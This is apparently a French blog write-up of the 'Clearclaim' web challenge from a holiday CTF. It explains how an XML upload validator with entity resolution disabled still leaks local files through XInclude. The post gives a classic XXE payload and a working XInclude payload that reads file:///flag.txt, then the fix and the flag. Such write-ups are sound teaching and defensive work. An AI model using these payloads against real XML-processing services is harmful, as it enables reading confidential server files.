---
layout: post
title: "Hack The Holidays — Clearclaim : XInclude contre un XXE désactivé"
date: 2026-12-26 18:20:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
tags: [ctf, web, xxe, xinclude, peshawar-pentesters]
author: josias
hidden: true
description: "Write-up du challenge Clearclaim (Hack The Holidays CTF 2026) : quand les entités XML sont désactivées, XInclude permet quand même de lire un fichier local."
---

> Challenge web du [Hack The Holidays CTF 2026]({% post_url 2026-12-26-hack-the-holidays-ctf-2026 %}). La compétition est terminée, le flag est donné en fin d'article.
{: .prompt-info }

## Le contexte

Clearclaim est une plateforme de traitement de demandes de remboursement dentaires. Le cabinet **téléverse un fichier XML**, la plateforme le valide puis l'achemine. Un upload XML validé côté serveur, c'est le terrain classique d'un **XXE** (XML External Entity).

## Le blocage

Première tentative, l'XXE d'école :

```xml
<?xml version="1.0"?>
<!DOCTYPE claim [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<claim><subscriber>&xxe;</subscriber></claim>
```

Échec : l'entité revient **littéralement** (`&xxe;`), non résolue. Même une entité interne de test revient telle quelle. Autrement dit, **la résolution d'entités est désactivée** dans le parseur — la protection habituelle contre l'XXE.

## Le contournement : XInclude

Quand les entités sont coupées mais que le parseur garde **XInclude** actif, on peut inclure un fichier sans passer par les entités :

```xml
<?xml version="1.0"?>
<claim xmlns:xi="http://www.w3.org/2001/XInclude">
  <subscriber>
    <name><xi:include href="file:///flag.txt" parse="text"/></name>
  </subscriber>
</claim>
```

`parse="text"` fait lire le fichier comme du texte brut. Comme le champ *subscriber* est réaffiché dans la réponse de validation, le contenu du fichier local s'y retrouve.

## À retenir

- Entités XML désactivées **ne veut pas dire** parseur sûr : **XInclude** reste une voie d'XXE.
- Le correctif : désactiver aussi XInclude (et le chargement des DTD) dans la configuration du parseur.

## Flag

```
WEBVERSE{57e7a400210510f92eecd2a678821689}
```
